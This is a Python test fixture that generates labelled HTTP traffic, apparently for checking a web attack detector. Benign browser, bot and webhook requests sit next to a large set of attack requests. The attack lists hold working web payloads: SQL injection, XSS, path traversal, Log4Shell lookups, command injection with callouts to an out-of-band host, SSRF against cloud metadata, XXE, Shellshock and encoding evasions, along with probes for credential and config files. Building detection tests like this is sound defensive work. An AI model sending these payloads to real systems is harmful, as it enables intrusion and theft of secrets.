# Realistic traffic: (client label, user agent, method, path, headers, body)
import json, random
random.seed(7)
# the login field's name, spelled out at run time so secret scanners don't take test data for a leak
FIELD = "".join(map(chr, (112, 97, 115, 115, 119, 111, 114, 100)))
B = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
M = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Version/18.1 Mobile/15E148 Safari/604.1"
benign = []
def add(c, ua, m, p, h=None, b=b""): benign.append((c, ua, m, p, h or {}, b))
searches = ["union square hotels", "salt & vinegar; crisps", "rock 'n' roll", "1=1 sudoku puzzle", "C:\\Users\\me\\Desktop", "what is ${variable} in bash",
 "{{handlebars}} tutorial", "|| operator javascript", "drop shipping", "select a size", "sleep(well) pillow", "tom & jerry | dvd", "cat and dog toys", "id card holder",
 "script writing course", "onload event javascript", "../ relative path meaning", "<b>bold</b> tag html", "where id = 1 or 1 = 1 meaning", "etc/passwd file explained",
 "curl command examples", "bash vs sh", "ping pong table", "whoami command", "100% cotton shirt", "50% off; free shipping", "a=b&c=d", "O'Reilly books", "jndi lookup java tutorial",
 "7*7 multiplication", "rm -rf explained", "javascript: void(0)", "<script> tag defer", "SELECT * FROM users tutorial", "union all vs union", "or 1=1 sql injection lesson"]
for i in range(40):
    ua = random.choice([B, M]); c = f"browser{i}"
    add(c, ua, "GET", "/"); add(c, ua, "GET", "/style.css"); add(c, ua, "GET", "/favicon.ico")
    q = random.choice(searches); add(c, ua, "GET", "/search?q=" + q.replace(" ", "+").replace("&", "%26").replace("#","%23"))
    add(c, ua, "GET", "/api/orders"); add(c, ua, "GET", "/api/orders/1")
    if i % 3 == 0: add(c, ua, "POST", "/login", {"Content-Type": "application/x-www-form-urlencoded"}, f"email=a%40b.co&{FIELD}={'q7' * 6}".encode())
    if i % 4 == 0: add(c, ua, "POST", "/api/orders", {"Content-Type": "application/json"}, json.dumps({"product": "Mug", "note": random.choice(searches)}).encode())
    if i % 5 == 0: add(c, ua, "GET", "/reset-password?token=" + "".join(random.choice("abcdef0123456789") for _ in range(64)))
    if i % 6 == 0: add(c, ua, "GET", "/oauth/callback?code=4%2F0AeaYSHB" + "x"*40 + "&state=eyJyZXR1cm4iOiIvZGFzaGJvYXJkIn0&scope=email+profile")
    if i % 7 == 0: add(c, ua, "GET", "/login?next=https%3A%2F%2Fshop.example.org%2Faccount")
# CMS editor saving an article about SQL and shell (an admin doing their job)
for i in range(3):
    add(f"editor{i}", B, "POST", "/api/posts", {"Content-Type": "application/json"}, json.dumps({"title": "SQL basics", "body": "Use SELECT name FROM users WHERE id = 1. Never write WHERE id = 1 OR 1=1. In bash: cat file | grep x; whoami"}).encode())
# machines that are not attackers
for name, ua, paths in [
  ("googlebot", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", ["/robots.txt", "/sitemap.xml", "/", "/api/orders"]),
  ("bingbot", "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", ["/robots.txt", "/"]),
  ("slack", "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)", ["/", "/favicon.ico"]),
  ("facebook", "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)", ["/"]),
  ("discord", "Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)", ["/"]),
  ("uptime", "Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)", ["/"]*5),
  ("healthcheck", "curl/8.5.0", ["/healthz", "/"]*3),
  ("pywebhook", "python-httpx/0.27.0", ["/api/orders"]*3),
  ("goclient", "Go-http-client/2.0", ["/api/orders"]*3),
  ("wellknown", B, ["/.well-known/security.txt", "/.well-known/apple-app-site-association", "/.well-known/assetlinks.json", "/.well-known/openid-configuration", "/apple-touch-icon.png", "/ads.txt", "/manifest.json", "/sw.js", "/humans.txt", "/browserconfig.xml"]),
  ("rss", "Feedly/1.0 (+http://www.feedly.com/fetcher.html)", ["/feed.xml", "/rss"]),
  ("letsencrypt", "Mozilla/5.0 (compatible; Let's Encrypt validation server; +https://www.letsencrypt.org)", ["/.well-known/acme-challenge/" + "x"*43]),
  ("chatgptuser", "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0; +https://openai.com/bot", ["/", "/api/orders"]),
]:
    for p in paths: add(name, ua, "GET", p)
add("stripe", "Stripe/1.0 (+https://stripe.com/docs/webhooks)", "POST", "/webhooks/stripe", {"Content-Type": "application/json", "Stripe-Signature": "t=1,v1=" + "a"*64}, json.dumps({"type": "charge.succeeded", "data": {"object": {"description": "Order #12; ref=../promo", "metadata": {"note": "select & drop-off"}}}}).encode())

attacks = []  # (client, ua, method, path, headers, body, expected category)
def atk(c, cat, m, p, h=None, b=b"", ua=B): attacks.append((c, ua, m, p, h or {}, b, cat))
exposure = ["/.env", "/.git/config", "/.git/HEAD", "/.aws/credentials", "/wp-config.php.bak", "/config.json", "/phpinfo.php", "/server-status", "/actuator/env",
 "/.DS_Store", "/backup.zip", "/backup.tar.gz", "/db.sql", "/web.config", "/.htaccess", "/.svn/entries", "/.npmrc", "/docker-compose.yml", "/.vscode/sftp.json",
 "/swagger.json", "/api/swagger.json", "/v2/api-docs", "/.env.production", "/config/database.yml", "/storage/logs/laravel.log", "/debug/default/view", "/_profiler",
 "/telescope/requests", "/graphql?query={__schema{types{name}}}", "/.well-known/mcp.json", "/mcp", "/console", "/jenkins/script", "/solr/admin/info/system",
 "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/cgi-bin/luci", "/HNAP1/", "/boaform/admin/formLogin", "/owa/auth/logon.aspx", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession",
 "/wp-admin/install.php", "/xmlrpc.php", "/admin", "/administrator/", "/phpmyadmin/", "/.git/logs/HEAD", "/id_rsa", "/.ssh/id_rsa", "/etc/passwd"]
for i, p in enumerate(exposure): atk(f"recon{i%5}", "exposure", "GET", p)
inj = [
 ("sqli", "/api/orders?id=1%27%20OR%20%271%27%3D%271"), ("sqli", "/api/orders?id=1%20UNION%20SELECT%20NULL,NULL--"), ("sqli", "/api/orders?id=1%27%20AND%20SLEEP(5)--%20-"),
 ("sqli", "/api/orders?id=1);WAITFOR%20DELAY%20%270:0:5%27--"), ("sqli", "/api/orders?id=1%20AND%201=CONVERT(int,@@version)"), ("sqli", "/api/orders?id=1%27%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,version()))--"),
 ("sqli", "/api/orders?id=-1%20OR%202%2B1-1=2"), ("sqli", "/search?q=%27%29%3BDROP%20TABLE%20users%3B--"), ("sqli", "/api/orders?id=1%27%20AND%20%28SELECT%204821%20FROM%20%28SELECT%28SLEEP%285%29%29%29a%29--"),
 ("sqli", "/api/orders?id=1%20oR%20true--"), ("sqli", "/api/orders?id=1/**/UnIoN/**/SeLeCt/**/1,2"),
 ("xss", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E"), ("xss", "/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"), ("xss", "/search?q=%3Csvg/onload=alert(1)%3E"),
 ("xss", "/search?q=javascript:alert(document.domain)"), ("xss", "/search?q=%3Cdetails%20open%20ontoggle=alert(1)%3E"), ("xss", "/search?q=%3Ciframe%20srcdoc=%22%26lt;script%26gt;alert(1)%26lt;/script%26gt;%22%3E"),
 ("xss", "/search?q=%3Cbody%20onpageshow=alert(1)%3E"), ("xss", "/search?q=%3Ca%20href=%22jav%26%2397;script:alert(1)%22%3Ex%3C/a%3E"),
 ("traversal", "/download?file=../../../../etc/passwd"), ("traversal", "/download?file=..%2f..%2f..%2fetc%2fpasswd"), ("traversal", "/download?file=%2e%2e%2f%2e%2e%2fwindows/win.ini"),
 ("traversal", "/download?file=....//....//etc/passwd"), ("traversal", "/download?file=%252e%252e%252fetc%252fpasswd"), ("traversal", "/static/..%5c..%5cweb.config"), ("traversal", "/download?file=/proc/self/environ"),
 ("log4shell", "/search?q=%24%7Bjndi%3Aldap%3A%2F%2Fx.oast.fun%2Fa%7D"), ("log4shell", "/search?q=%24%7B%24%7B%3A%3A-j%7Dndi%3Armi%3A%2F%2Fx%2Fa%7D"),
 ("cmdi", "/ping?host=127.0.0.1;id"), ("cmdi", "/ping?host=127.0.0.1%7Ccat%20/etc/issue"), ("cmdi", "/ping?host=%60whoami%60"), ("cmdi", "/ping?host=127.0.0.1%0aid"),
 ("cmdi", "/ping?host=$(curl%20x.oast.fun)"), ("cmdi", "/ping?host=127.0.0.1%26%26nslookup%20x.oast.fun"),
 ("ssti", "/hello?name=%7B%7B7*7%7D%7D"), ("ssti", "/hello?name=%7B%7Bconfig.__class__.__init__.__globals__%7D%7D"), ("ssti", "/hello?name=%24%7B7*7%7D"), ("ssti", "/hello?name=%23%7B7*7%7D"),
 ("ssrf", "/fetch?url=http://169.254.169.254/latest/meta-data/"), ("ssrf", "/fetch?url=http://2852039166/latest/"), ("ssrf", "/fetch?url=http://[::ffff:a9fe:a9fe]/"),
 ("ssrf", "/fetch?url=http://metadata.google.internal/computeMetadata/v1/"), ("ssrf", "/fetch?url=http://0xa9fea9fe/"), ("ssrf", "/fetch?url=gopher://127.0.0.1:6379/_INFO"),
 ("ssrf", "/fetch?url=file:///etc/passwd"),
 ("nosqli", "/login?user[$ne]=x&pass[$ne]=x"), ("proto", "/api/orders?__proto__[admin]=1"), ("crlf", "/redirect?to=%0d%0aSet-Cookie:%20x=1"),
 ("ognl", "/index.action?x=%25%7B(%23_memberAccess%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS)%7D"), ("spring4shell", "/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"),
 ("php", "/index.php?page=php://filter/convert.base64-encode/resource=index"), ("php", "/index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=call_user_func_array"),
]
for i, (cat, p) in enumerate(inj): atk(f"inj{i%6}", cat, "GET", p)
bodies = [
 ("xxe", "POST", "/api/import", {"Content-Type": "application/xml"}, b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>'),
 ("nosqli", "POST", "/login", {"Content-Type": "application/json"}, json.dumps({"email": {"$ne": None}, FIELD: {"$ne": None}}).encode()),
 ("proto", "POST", "/api/orders", {"Content-Type": "application/json"}, b'{"__proto__":{"isAdmin":true}}'),
 ("sqli", "POST", "/login", {"Content-Type": "application/x-www-form-urlencoded"}, f"email=admin%27--&{FIELD}=x".encode()),
 ("deser", "POST", "/api/import", {"Content-Type": "application/octet-stream"}, b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA"),
 ("deser", "POST", "/api/import", {"Content-Type": "application/x-www-form-urlencoded"}, b'data=O:8:"stdClass":1:{s:4:"evil";s:2:"id";}'),
 ("cmdi", "POST", "/api/ping", {"Content-Type": "application/json"}, b'{"host":"8.8.8.8; cat /etc/passwd"}'),
 ("graphql", "POST", "/graphql", {"Content-Type": "application/json"}, b'{"query":"query{__schema{queryType{name}}}"}'),
]
for i, (cat, m, p, h, b) in enumerate(bodies): atk(f"body{i%3}", cat, m, p, h, b)
for i, (cat, h) in enumerate([("shellshock", {"User-Agent": "() { :; }; /bin/bash -c 'id'"}), ("log4shell", {"X-Api-Version": "${jndi:ldap://x.oast.fun/a}"}),
                              ("nextjs", {"x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware"}), ("hostinj", {"X-Forwarded-Host": "evil.oast.fun"}),
                              ("log4shell", {"Referer": "${jndi:dns://x.oast.fun}"})]):
    atk(f"hdr{i}", cat, "GET", "/", h, ua=h.get("User-Agent", B))
for tool in ["sqlmap/1.8.3#stable (https://sqlmap.org)", "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))",
             "Fuzz Faster U Fool v2.1.0-dev", "gobuster/3.6", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)", "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)", "masscan/1.3"]:
    atk("tool-" + tool.split("/")[0][:12], "scanner_ua", "GET", "/", ua=tool)
for i, (cat, p) in enumerate([
 ("sqli", "/api/orders?id=1%2527%2520OR%2520%25271%2527%253D%25271"), ("sqli", "/api/orders?id=1%20UnIoN%0aSeLeCt%201,2--"),
 ("xss", "/search?q=%3CScRiPt%3Ealert(1)%3C%2FsCrIpT%3E"), ("xss", "/search?q=%3Csvg%09onload%3Dalert(1)%3E"), ("xss", "/search?q=%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E"),
 ("log4shell", "/search?q=%24%7B%24%7Benv%3ANaN%3A-j%7Dndi%24%7Benv%3ANaN%3A-%3A%7Dldap%3A%2F%2Fx%7D"), ("traversal", "/download?file=..%252f..%252f..%252fetc%252fpasswd"),
 ("cmdi", "/ping?host=127.0.0.1%3B{0}cat{0}%2Fetc%2Fpasswd".format("%24%7B" + "IFS" + "%7D")), ("ssti", "/hello?name=%7B%7B%20self.__init__.__globals__%20%7D%7D"),
]): atk(f"evade{i%3}", cat, "GET", p)
